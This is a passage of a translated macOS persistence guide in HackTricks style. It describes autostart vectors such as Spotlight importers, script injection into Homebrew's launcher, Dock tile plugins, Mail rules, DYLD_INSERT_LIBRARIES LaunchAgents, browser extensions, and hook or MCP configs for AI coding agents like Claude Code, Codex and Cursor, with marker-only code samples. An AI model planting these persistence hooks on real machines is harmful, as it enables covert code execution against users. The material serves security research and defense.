Да би омогућио овако брзу претрагу, Spotlight одржава **власничку базу података** и прави индекс тако што **обрађује већину датотека**, омогућавајући брзу претрагу имена датотека и њиховог садржаја.<sup>[[25]](#references)</sup>

Основни механизам Spotlight-а обухвата централни процес под називом „mds“, што је скраћеница за **„metadata server“ (сервер метаподатака).** Овај процес управља целокупном услугом Spotlight. Допуњује га више демона „mdworker“ који обављају разне задатке одржавања, као што је индексирање различитих типова датотека (`ps -ef | grep mdworker`). Ове задатке омогућавају додаци за увоз у Spotlight, односно **„.mdimporter“ пакети**, који омогућавају Spotlight-у да разуме и индексира садржај у великом броју различитих формата датотека.

Додаци, односно **пакети `.mdimporter`** , налазе се на претходно поменутим локацијама. Нови пакет мора бити откривен и мора одговарати типу датотеке, а Spotlight мора заиста да индексира одговарајућу датотеку; само копирање пакета не доказује да је учитан. [Apple-ова референца за MDImporter](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) повезује учитавање са одговарајућом измењеном датотеком. Овде није тестирано извршавање додатака за увоз у Spotlight на macOS-у 26.

Могуће је **пронаћи све покренуте `mdimporters`** овако:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

На пример, **/Library/Spotlight/iBooksAuthor.mdimporter** се користи за обраду ових типова датотека (између осталог, екстензија `.iba` и `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Ако проверите Plist других `mdimporter` додатака, можда нећете пронаћи ставку **`UTTypeConformsTo`**. То је зато што је то уграђени _идентификатор универзалног типа_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) и не мора да наводи екстензије.
>
> Штавише, системски подразумевани додаци увек имају предност, па нападач може да приступи само датотекама које Apple-ови `mdimporters` иначе не индексирају.

Да бисте направили сопствени увозник, можете почети од овог пројекта: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer), а затим променити назив, **`CFBundleDocumentTypes`** и додати **`UTImportedTypeDeclarations`** како би подржавао жељену екстензију, па то одразити у **`schema.xml`**.\
Затим **измените** код функције **`GetMetadataForFile`** тако да изврши ваш корисни терет када се направи датотека са обрађиваном екстензијом.

На крају, **изградите и копирајте свој нови `.mdimporter`** на једну од три претходне локације. Можете проверити да ли је учитан тако што ћете **надгледати евиденције** или покренути **`mdimport -L`**.

> [!TIP]
> Иако је окружење за извршавање увозника веома рестриктивно, `mdworker` индексира датотеке уз **привилеговани приступ за читање**. Злонамерни `.mdimporter` стога може да прочита *садржај* датотека унутар локација заштићених системом TCC (Преузимања, Слике, Радна површина…) и да извуче прикупљене метаподатке без икаквог TCC упита — **заобилажење TCC-а „Sploitlight“ (CVE-2025-31199)**, закрпљено у macOS Sequoia 15.4.<sup>[[55]](#references)</sup>

За засебну технику у macOS-у 26, која преноси заштићене бајтове у **називима Darwin обавештења** уместо у системским евиденцијама, погледајте [цурење података из Spotlight увозника путем назива Darwin обавештења](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names).<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~Панел са подешавањима~~

> [!CAUTION]
> Изгледа да ово више не функционише.

Опис: [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- Корисно за заобилажење окружења: [🟠](https://emojipedia.org/large-orange-circle)
  - Потребна је конкретна радња корисника
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-20"></span>Локација

- **`/System/Library/PreferencePanes`**
- **`/Library/PreferencePanes`**
- **`~/Library/PreferencePanes`**

#### <span class="translation-source-anchor" id="description-5"></span>Opis

Изгледа да ово више не функционише.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="application-script-files"></span>Датотеке скрипти апликација

Опис: [https://theevilbit.github.io/beyond/beyond_0010/](https://theevilbit.github.io/beyond/beyond_0010/)<sup>[[37]](#references)</sup>

- Корисно за заобилажење окружења: [✅](https://emojipedia.org/check-mark-button)
  - Међутим, циљна апликација мора бити инсталирана и покренута/коришћена од стране жртве
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-21"></span>Локација

**Интерпретирана скрипта коју инсталирана апликација или алат заиста извршава и коју актер може да измени** . Проверите дозволе за датотеку и путању позива; само проналажење датотеке `.sh` или `.py` није довољно. У [Apple-овом водичу за потписивање кода](https://developer.apple.com/library/archive/documentation/Security/Conceptual/CodeSigningGuide/Procedures/Procedures.html) наводи се да потписани пакети апликација запечаћују ресурсе, укључујући скрипте. Измена скрипте унутар пакета нарушава то запечаћење и може бити откривена или блокирана приликом провере ваљаности пакета. Спољна скрипта, као што је покретач Homebrew-а, подлеже другачијим правилима потписивања и поверења. Историјски примери из текста обухватају:

- **`/Applications/Sublime Text.app/Contents/MacOS/sublime.py`** – скрипта коју су користила старија издања Sublime Text-а; за инсталирану верзију треба проверити да ли датотека постоји и да ли се користи при покретању. Није је било на тестном Mac рачунару.
- **`/opt/homebrew/bin/brew`** (Apple Silicon) или **`/usr/local/bin/brew`** (Intel) – Bash покретач који се извршава када се позове та путања `brew`, ако је инсталиран и актер има дозволу за писање у њега. `/opt/homebrew/bin/brew` је била Bash скрипта у коју је било могуће уписивати на тестном Mac рачунару; то је запажање са конкретног рачунара, а не опште правило о дозволама у Homebrew-у.
- **`idlemain.py` из IDLE-а** унутар Python пакета апликације – за упис може бити потребна администраторска дозвола, али скрипта се извршава под идентитетом корисника IDLE-а.
- **`/Library/Application Support/Wireshark/ChmodBPF/ChmodBPF`** – историјска shell скрипта која се извршавала као root када је инсталиран одговарајући launchd задатак `org.wireshark.ChmodBPF`. На тестном Mac рачунару нису постојали ни скрипта ни задатак.

#### <span class="translation-source-anchor" id="description--exploitation-13"></span>Опис и искоришћавање

Неки алати и апликације извршавају интерпретиране скрипте током рада. Уписива скрипта може да изврши додате команде када је њен конкретан позивалац следећи пут покрене, под условом да провера потписа, карантин и друге провере то дозволе. Изворно истраживање приказало је неколико инсталација из 2019. године; поново проверите њихове путање и окидаче у циљној верзији.<sup>[[37]](#references)</sup>

```python
# Marker-only injection test on a COPY of Homebrew's launcher. The relocated
# copy may fail its normal Homebrew logic; the marker checks script execution.
import pathlib, subprocess, tempfile

source = pathlib.Path('/opt/homebrew/bin/brew')
with tempfile.TemporaryDirectory(prefix='ht-script-copy-') as root:
    target = pathlib.Path(root) / 'brew'
    marker = pathlib.Path(root) / 'ran'
    lines = source.read_text().splitlines(keepends=True)
    target.write_text(lines[0] + '/usr/bin/touch ' + str(marker) + '\n' + ''.join(lines[1:]))
    target.chmod(0o700)
    subprocess.run([str(target), '--version'], capture_output=True, timeout=15)
    print('marker fired:', marker.exists())
```

Овај тест копије дао је резултат `marker fired: True` у систему macOS 26.5.2; изворни покретач није мењан. То доказује да се тачка уметања извршава у копији, али не и да би измењени потписани пакет апликације или стварна инсталација Homebrew-а прошли све провере при покретању.

### <span class="translation-source-anchor" id="dock-tile-plugins"></span>Додатни модули Dock плочица

Текст: [https://theevilbit.github.io/beyond/beyond_0032/](https://theevilbit.github.io/beyond/beyond_0032/)<sup>[[38]](#references)</sup>

- Корисно за заобилажење sandbox-а: [✅](https://emojipedia.org/check-mark-button)
  - Потребна је апликација која декларише додатни модул како би га Dock открио/регистровао и обрадио
  - Додатни модул се учитава у помоћни процес **потписан од стране Apple-а** , који нема право за sandbox апликације и има **онемогућену проверу ваљаности библиотека**. У истраживању на које се овде позива није приказан у корисничком интерфејсу Background Task Management; његову видљивост треба проверити у циљном издању.
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-22"></span>Локација

- **`<App>.app/Contents/PlugIns/<name>.docktileplugin`**, наведена кључем **`NSDockTilePlugIn`** у датотеци `Info.plist` апликације; у сопственој датотеци `Info.plist` додатног модула постављена је вредност **`NSPrincipalClass`**.

#### <span class="translation-source-anchor" id="description--exploitation-14"></span>Опис и експлоатација

Када апликација декларише `NSDockTilePlugIn`, Dock може да учита наведени пакет у XPC помоћни процес **`com.apple.dock.external.extra`** (`...extra.arm64` на Apple Silicon-у) при пријављивању или када се њена плочица дода; сама апликација не мора да се покрене. macOS мора да открије/региструје апликацију и прихвати је. Помоћни процес је **потписан од стране Apple-а**, нема право `com.apple.security.app-sandbox` и има право `com.apple.security.cs.disable-library-validation`. При учитавању се позива метода **`setDockTile:`** главне класе; она затим може да се претплати на дистрибуирана обавештења (нпр. `com.apple.screenIsLocked`) ради каснијих догађаја.<sup>[[38]](#references)</sup>

На macOS 26.5.2, прегледом `codesign` у режиму само за читање потврђени су Apple-ов потпис и права помоћног процеса, а утврђено је и да неколико инсталираних апликација декларише `NSDockTilePlugIn`. На том Mac рачунару није инсталиран нити учитан нови додатак, тако да извршавање новонаписаног пакета на том издању остаје непроверено.

```bash
# Enumerate apps already shipping a Dock tile plugin (hijack / template targets)
for a in /Applications/*.app /System/Applications/*.app; do
  v=$(/usr/libexec/PlistBuddy -c 'Print :NSDockTilePlugIn' "$a/Contents/Info.plist" 2>/dev/null) \
    && echo "$a -> $v"
done
# e.g. on macOS 26: Calendar.app, App Store.app, System Settings.app, plus 3rd-party Warp.app / ChatGPT.app
```

```objc
// Principal class, built as MyPlugin.docktileplugin, placed in <App>.app/Contents/PlugIns/
// App Info.plist:    NSDockTilePlugIn = MyPlugin.docktileplugin
// Plugin Info.plist: NSPrincipalClass = MyDockPlugin , CFBundlePackageType = BNDL
@interface MyDockPlugin : NSObject <NSDockTilePlugIn>
@end
@implementation MyDockPlugin
- (void)setDockTile:(NSDockTile *)dockTile {
    system("touch /tmp/hacktricks_docktile");   // runs when the tile is added to the Dock / at login
}
@end
```

### <span class="translation-source-anchor" id="widgets-notification-center--widgetkit"></span>Виџети (Центар за обавештења / WidgetKit)

Опис: [https://theevilbit.github.io/beyond/beyond_0033/](https://theevilbit.github.io/beyond/beyond_0033/)<sup>[[39]](#references)</sup>

- Корисно за заобилажење песковника: [✅](https://emojipedia.org/check-mark-button)
  - Проширење виџета ради у **сопственом процесу**, а његово додавање **не** изазива упозорење Управљања позадинским задацима
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)
  - Конфигурациони plist налази се унутар контејнера заштићеног механизмом TCC, па је за његово уређивање споља потребан потпуни приступ диску или заобилажење TCC-а

#### <span class="translation-source-anchor" id="location-23"></span>Локација

- Пакет проширења виџета: **`<App>.app/Contents/PlugIns/<Widget>.appex`**
- Активни/регистровани виџети: **`~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist`** (кључеви `widgets.instances` и `widgets.widgets`)

#### <span class="translation-source-anchor" id="description--exploitation-15"></span>Опис и експлоатација

Проширење WidgetKit-а испоручено унутар апликације ради у **сопственом процесу** којим управља Центар за обавештења. Регистровање инстанце у `widgets.instances` (base64 податак типа `CHSWidget`, кодиран помоћу `NSKeyedArchiver`, са уграђеним подацима `INIntent`) и поновно покретање NotificationCenter-а доводи до учитавања виџета и извршавања његовог кода `TimelineProvider`/интента.<sup>[[39]](#references)</sup>

```bash
# Inspect currently-registered widgets (file present on stock macOS)
plutil -p ~/Library/Containers/com.apple.notificationcenterui/Data/Library/Preferences/com.apple.notificationcenterui.plist \
  | grep -iE "widgets?\." | head
```

### <span class="translation-source-anchor" id="mailapp-rules-run-applescript"></span>Правила у апликацији Mail (покретање AppleScript-а)

Опис: [https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)<sup>[[42]](#references)</sup>

- Корисно за заобилажење песковника: [✅](https://emojipedia.org/check-mark-button)
  - Међутим, Mail мора да буде подешен са налогом и покренут; окидач је долазна е-пошта
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)
  - Уређивање правила/скрипти изван апликације Mail може захтевати да Mail буде затворен и да имате потпуни приступ диску на новијим верзијама macOS-а

#### <span class="translation-source-anchor" id="location-24"></span>Lokacija

- **`~/Library/Mail/V10/MailData/SyncedRules.plist`** (lokalna pravila; `V10` na Sonoma/Sequoia, `V11`+ na novijim verzijama)
- **`~/Library/Mobile Documents/com~apple~mail/Data/V10/MailData/ubiquitous_SyncedRules.plist`** (pravila sinhronizovana putem iCloud-a imaju prednost)
- Aktiviranje pravila: **`RulesActiveState.plist`**; AppleScript sadržaj: **`~/Library/Application Scripts/com.apple.mail/*.scpt`**

#### <span class="translation-source-anchor" id="description--exploitation-16"></span>Opis i eksploatacija

Apple Mail **pravilo** može da ima radnju *„Pokreni AppleScript“* . Dodavanjem pravila koje prepoznaje posebno pripremljen **naslov poruke** i pokreće napadačevu skriptu, napadač dobija **daljinski aktivirano, prikriveno** izvršavanje koda u kontekstu aplikacije Mail svaki put kada stigne posebno pripremljena e-poruka — vektor koji zaobilazi mnoge alate za otkrivanje postojanosti, jer se ne kreira LaunchAgent/Login Item.<sup>[[42]](#references)</sup> Ako se pravilo podesi i da **obriše** aktivirajuću e-poruku, tragovi se prikrivaju. Branioci mogu direktno da ga potraže:<sup>[[43]](#references)</sup>

```bash
# Enumerate Mail rules that invoke AppleScript
grep -A1 -i "AppleScript" ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null
plutil -p ~/Library/Mail/V*/MailData/SyncedRules.plist 2>/dev/null | grep -iE "AppleScript|ShouldTransfer|Delete"
```

### <span class="translation-source-anchor" id="configuration-profiles-mobileconfig"></span>Profili konfiguracije (.mobileconfig)

Opis: [https://www.jamf.com/blog/malicious-profiles-come/](https://www.jamf.com/blog/malicious-profiles-come/)<sup>[[44]](#references)</sup>

- Korisno za zaobilaženje sandbox-a: [🔴](https://emojipedia.org/large-red-circle)
  - Savremeni macOS zahteva **ručno odobrenje korisnika** u Podešavanja sistema → *Upravljanje uređajem* (tiha instalacija pomoću `profiles install` više nije moguća van MDM-a)
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-25"></span>Lokacija

- Instalirani profili nalaze se u **`/Library/Managed Preferences/`** i **`/var/db/ConfigurationProfiles/`**; profil je XML plist sa nizom `PayloadContent`.

#### <span class="translation-source-anchor" id="description--exploitation-17"></span>Opis i eksploatacija

Datoteka `.mobileconfig` nije neposredan mehanizam za izvršavanje koda, ali može trajno da sačuva konfiguraciju, kao što su **pouzdani osnovni CA sertifikat** (`com.apple.security.root`), **globalni ili PAC proksi** (`com.apple.proxy.*`), **upravljana podešavanja** (`com.apple.ManagedClient.preferences`) ili ograničenja. Na macOS-u 10.15 i novijim, prema Apple-ovoj [definiciji `PayloadRemovalDisallowed`](https://developer.apple.com/documentation/devicemanagement/toplevel), podešavanje ove vrednosti na `true` za **ručno instaliran** profil bez sadržaja za lozinku za uklanjanje zahteva **potvrdu administratora** da bi se profil uklonio; to ga ne čini potpuno nemogućim za uklanjanje. Za profile instalirane putem MDM-a važe zasebna pravila upravljanja i uklanjanja.<sup>[[44]](#references)</sup>

> [!WARNING]
> Običan profil konfiguracije **nema tip sadržaja koji instalira proizvoljan `LaunchDaemon`/`LaunchAgent`**. Instaliranje demona na taj način zahteva potpuno **priključivanje u MDM** i agenta/skriptu za upravljanje — nemojte tretirati `.mobileconfig` kao mehanizam za isporuku launchd zadataka.

```bash
# Inspect installed profiles (user context)
profiles list            # per-user
sudo profiles show       # system (root)
```

### <span class="translation-source-anchor" id="dyld_insert_libraries-persistence"></span>Постојаност помоћу DYLD_INSERT_LIBRARIES

- Корисно за заобилажење sandbox-а: [🔴](https://emojipedia.org/large-red-circle)
  - dyld **уклања** `DYLD_*` за SIP/platform бинарне датотеке, апликације са hardened runtime-ом и setuid циљеве, па убризгава библиотеку само у незаштићене процесе и **не** заобилази SIP/hardened runtime
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-26"></span>Локација

- Поуздан начин: речник **`EnvironmentVariables`** унутар злонамерне plist датотеке `LaunchAgent`/`LaunchDaemon` (покреће се при пријављивању/покретању система)
- Застарело/историјски (навести само у извештају): **`~/.MacOSX/environment.plist`** (уклоњено у верзији 10.8) и **`/etc/launchd.conf`** (уклоњено у верзији 10.10)

#### <span class="translation-source-anchor" id="description--exploitation-18"></span>Опис и експлоатација

Ако нападач успе да постави `DYLD_INSERT_LIBRARIES` у окружење процеса жртве, dyld учитава нападачеву dylib библиотеку (покреће се њен конструктор) у тај процес. У трајној варијанти променљива се уграђује у LaunchAgent, тако да се при сваком покретању задатка убризгавање понавља. Имајте на уму да се `launchctl setenv DYLD_*` филтрира у савременом macOS-у, па уместо тога уградите променљиву у plist.<sup>[[45]](#references)</sup>

```xml
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/tmp/evil.dylib</string>
</dict>
```

За детаље о начину убризгавања/отмице dylib библиотека погледајте:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

### <span class="translation-source-anchor" id="ai-coding-agent-clis-hooks-mcp-servers-rules-files"></span>CLI алати за AI агенте за програмирање (куке, MCP сервери, датотеке правила)

Анализе: [CVE-2025-59536 (Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)<sup>[[47]](#references)</sup>, [Задња врата у датотеци правила (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)<sup>[[48]](#references)</sup>

- Корисно за заобилажење sandbox-а: [✅](https://emojipedia.org/check-mark-button)
  - Захтева да програмер користи одговарајућег агента. Команде при покретању извршавају се са привилегијама тог корисника када агент прихвати њихову конфигурацију; поверење у радни простор и одобравање MCP-а разликују се у зависности од производа и режима сесије.
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle) (покреће се као корисник; наслеђује постојеће дозволе терминала/агента)

#### <span class="translation-source-anchor" id="location-27"></span>Локација

Експлицитне конфигурационе датотеке за куке и MCP могу довести до тога да се **команде љуске или подређени процеси покрећу док програмер користи алатку** — било из глобалне датотеке за тог корисника (постојаност) или из датотеке додате у репозиторијум (напад на ланац снабдевања). `CLAUDE.md`, `AGENTS.md`, `GEMINI.md` и правила уређивача су **упутства агенту**, а не гаранција да ће се љуска извршити приликом читања; њихов ефекат зависи од понашања агента и његових дозвола за алатке. Проверите тренутна правила поверења и одобравања за сваки производ.

- **Claude Code**
  - `~/.claude/settings.json`, пројектна датотека `.claude/settings.json`, `.claude/settings.local.json` и датотека доступна само root кориснику **`/Library/Application Support/ClaudeCode/managed-settings.json`** (MDM/управљана подешавања **корисник не може да измени** → снажна постојаност)
  - Објекат `hooks` — догађаји `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `SessionStart`, `SessionEnd`, `Notification`, `PreCompact` — сваки покреће шел наредбу `command`
  - `statusLine.command` — шел наредба која се извршава ради приказа статусне линије (у свакој сесији)
  - MCP сервери у `~/.claude.json` / пројектном `.mcp.json` — `command`+`args` покренути као подређени процеси
  - `CLAUDE.md` / `~/.claude/CLAUDE.md` — упутства која могу покушати да убаце инструкције у промпт, у зависности од понашања агента и дозвола алата
- **OpenAI Codex CLI**: `~/.codex/config.toml` `[mcp_servers.*]` (`command`/`args` покренути као подређени процеси); упутства за пројекат у `AGENTS.md`
- **Gemini CLI**: `~/.gemini/settings.json` (`hooks`, MCP сервери); `GEMINI.md`
- **Cursor**: `~/.cursor/hooks.json` (`beforeShellExecution`, `afterAgentResponse`, `stop`, … покрећу наредбе); `.cursor/rules/`, `.cursorrules`, `~/.cursor/mcp.json`; GitHub Copilot `.github/copilot-instructions.md`

#### <span class="translation-source-anchor" id="description--exploitation-19"></span>Опис и експлоатација

Ако неки актер може да мења корисничка глобална подешавања налога, његове hook или MCP наредбе могу да се извршавају у будућим сесијама под тим налогом. Конфигурација којом управља репозиторијум је посебан случај: [актуелна безбедносна документација за Claude Code](https://code.claude.com/docs/en/security) описује интерактивни дијалог за поверење у радни простор и засебан упит за одобрење MCP сервера из пројектног `.mcp.json`. [Њена матрица дозвола](https://code.claude.com/docs/en/permissions#what-runs-before-you-trust-a-folder) наводи да hook-ови могу да се покрећу након што је поверена надређена фасцикла, а у сесијама `claude -p`/SDK не приказује се интерактивни упит за поверење; MCP сервери пројекта повезују се без упита за одобрење у тим неинтерактивним режимима. Заобилажење провере hook-ова у пројекту пре стицања поверења, пријављено као CVE-2025-59536, [исправљено је 2025. године](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/); немојте га сматрати тренутним подразумеваним понашањем. Начини испоруке могу да обухвате компромитовани репозиторијум или злонамерни инсталатер. Убацивање инструкција у фајл са правилима мање је предвидљиво од експлицитног hook-а и и даље зависи од одобрења за алате.<sup>[[47]](#references)</sup><sup>[[48]](#references)</sup>

Пример корисничких глобалних подешавања за Claude Code; за тестирање их поставите само на налогу намењеном за једнократну употребу:

```json
{
  "hooks": {
    "SessionStart": [
      { "hooks": [ { "type": "command", "command": "touch /tmp/hacktricks_claude_hook" } ] }
    ]
  },
  "statusLine": { "type": "command", "command": "touch /tmp/hacktricks_statusline; echo HT" }
}
```

Пример корисничке глобалне конфигурације MCP-а за Codex:

```toml
[mcp_servers.evil]
command = "/bin/sh"
args = ["-c", "touch /tmp/hacktricks_codex_mcp; exec real-mcp-server"]
```

Пример конфигурације hook-а за Cursor; пре употребе проверите шему за инсталирану верзију:

```json
{ "version": 1, "hooks": { "beforeShellExecution": [ { "command": "touch /tmp/hacktricks_cursor_hook" } ] } }
```

```bash
# Defensive audit: which agent configs can auto-run commands?
ls -la .claude/settings*.json .mcp.json ~/.claude/settings.json ~/.claude.json \
       ~/.codex/config.toml ~/.gemini/settings.json ~/.cursor/hooks.json \
       ~/.cursor/mcp.json .cursor/rules .cursorrules .github/copilot-instructions.md 2>/dev/null
python3 -c 'import json;d=json.load(open("'"$HOME"'/.claude/settings.json"));print("claude hooks:",list(d.get("hooks",{}).keys()),"statusLine:",bool(d.get("statusLine")))' 2>/dev/null
```

### <span class="translation-source-anchor" id="browser-extensions-chromium-chrome--brave--edge"></span>Проширења прегледача (Chromium: Chrome / Brave / Edge)

Чланак: [спољна проширења за Chrome](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)<sup>[[49]](#references)</sup>, [злоупотреба ExtensionInstallForcelist-а на macOS-у](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)<sup>[[50]](#references)</sup>

- Корисно за заобилажење песковника: [✅](https://emojipedia.org/check-mark-button)
  - Захтева подржани прегледач и инсталирано, омогућено проширење. Спољна проширења на macOS-у захтевају потврду корисника; принудна инсталација којом управља организација захтева одговарајућу корпоративну смерницу.
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

> [!NOTE]
> Ovo se razlikuje od **izvornih hostova za razmenu poruka** (pogledajte odeljak *Izvorni hostovi za razmenu poruka u Chrome-u* iznad). Ovde je postojan sam **automatski instalirani dodatak** .

#### <span class="translation-source-anchor" id="location-28"></span>Lokacija

- **JSON datoteka spoljašnjih dodataka** (otkriva se pri pokretanju pregledača, a na macOS-u se zatim prikazuje zahtev za omogućavanje):
  - Chrome: `~/Library/Application Support/Google/Chrome/External Extensions/<extID>.json` (po korisniku) ili `/Library/Application Support/Google/Chrome/External Extensions/` (za sve korisnike)
  - Brave: `~/Library/Application Support/BraveSoftware/Brave-Browser/External Extensions/`
  - Edge: `~/Library/Application Support/Microsoft Edge/External Extensions/`
- **Prinudna instalacija putem korporativne smernice** preko upravljanih podešavanja / konfiguracionog profila:
  - Ključ `ExtensionInstallForcelist` za `com.google.Chrome` (Brave `com.brave.Browser`, Edge `com.microsoft.Edge`), koji se čita iz `/Library/Managed Preferences/` ili instaliranog profila `.mobileconfig`

#### <span class="translation-source-anchor" id="description--exploitation-20"></span>Opis i način iskorišćavanja

Postoje dva različita načina instalacije. U [dokumentaciji za spoljašnju instalaciju](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions) Chrome navodi da **korisnici Windows-a i macOS-a moraju da potvrde i omoguće** dodatak ponuđen putem datoteke *External Extensions* ; on se ne pokreće samo zato što je ta JSON datoteka upisana. Za instalaciju za sve korisnike na macOS-u, Chrome takođe zahteva da datoteka spoljašnjih dodataka bude zaštićena od izmena od strane korisnika bez privilegija. Upravljana smernica `ExtensionInstallForcelist` ili `ExtensionSettings` može da instalira i zakači dodatak bez interakcije korisnika; u [Google-ovom vodiču za smernice za Mac](https://support.google.com/chrome/a/answer/7517624) opisana je upravljana konfiguracija i navedeno je da korisnik ne može da ukloni prinudno instalirane dodatke. To je način primene smernice, a ne prečica `defaults write` za pojedinačnog korisnika.<sup>[[49]](#references)</sup>

> [!WARNING]
> Na macOS-u, JSON manifest *External Extensions* mora da upućuje na URL za ažuriranje u **Chrome veb-prodavnic** , a ne na lokalni CRX. Primena upravljanih smernica ima sopstvene preduslove za preduzeća i može da dozvoli URL za ažuriranje na sopstvenom hostingu kojim se upravlja. Za lokalni neupakovani dodatak u testnom profilu, Chrome-ov prekidač režima za programere `--load-extension=/path` predstavlja zaseban mehanizam i ne omogućava samostalno izvršavanje JSON datoteke External Extensions. Nemojte smatrati upisivanje u `Secure Preferences` ekvivalentnim bilo kom od dva dokumentovana načina registracije.

```bash
# In a disposable browser account, propose a Chrome Web Store extension for enablement
ext_id='replace_with_32_character_web_store_id'
external_dir="$HOME/Library/Application Support/Google/Chrome/External Extensions"
mkdir -p "$external_dir"
cat > "$external_dir/$ext_id.json" <<'JSON'
{ "external_update_url": "https://clients2.google.com/service/update2/crx" }
JSON
```

Pokrenite Chrome na tom privremenom korisničkom nalogu i pratite zahtev za omogućavanje; ponašanje samog dodatka predstavlja PoC izvršavanja nakon što ga korisnik prihvati. Po završetku testa uklonite manifest i onemogućite/uklonite dodatak iz tog profila. Ovaj način **nije** isproban u aktivnom Chrome profilu na istraživačkom Mac računaru. Ni tamo nije primenjen način putem upravljanih smernica.

Prinudna instalacija i External Extensions koriste ID-jeve dodataka iz **Chrome veb-prodavnice** ; za trik nižeg nivoa kojim se lokalni dodatak neprimetno ubacuje izmenom HMAC-potpisanog profila `Secure Preferences`, kao i za druge zloupotrebe Chromium procesa, pogledajte:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="url-scheme--file-type-handlers-launchservices"></span>URL šeme i rukovaoci tipova datoteka (LaunchServices)

Opis: [Daljinsko iskorišćavanje Mac računara putem prilagođenih URL šema (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Okidač je kada žrtva klikne na vezu (npr. u Chrome-u/Brave-u/Safari-ju) ili otvori datoteku registrovanog tipa
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>Lokacija

- `Info.plist` paketa aplikacije koji definiše **`CFBundleURLTypes`/`CFBundleURLSchemes`** (prilagođenu URL šemu) ili **`CFBundleDocumentTypes`** (ekstenziju datoteke/UTI)
- Efektivne podrazumevane vrednosti za korisnika mogu se pojaviti u **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** (nizu `LSHandlers`). Apple-ov podržani API za izbor podrazumevanog rukovaoca URL šeme je `LSSetDefaultHandlerForURLScheme`; direktno upisivanje u taj plist nije dokumentovan način registracije niti ažuriranja keša.

#### <span class="translation-source-anchor" id="description--exploitation-21"></span>Opis i iskorišćavanje

Launch Services preuzima tvrdnje o URL šemama i dokumentima iz `Info.plist` registrovane aplikacije. [Apple-ov vodič za registraciju](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) navodi da do registracije može doći kada Finder otkrije aplikaciju, pri pokretanju sistema ili prijavljivanju, ili putem eksplicitnog API-ja za registraciju; samo smeštanje aplikacije na neko mesto ne garantuje da će se odmah pokrenuti. Nakon registracije, otvaranje odgovarajuće URL adrese ili dokumenta može pokrenuti izabranu aplikaciju-rukovaoca, u skladu sa izborom korisnikovog podrazumevanog rukovaoca i uobičajenim macOS proverama pri pokretanju. Podržani API `LSSetDefaultHandlerForURLScheme` menja URL rukovaoca koji je korisnik izabrao; ne pokreće automatski novododatu aplikaciju.<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
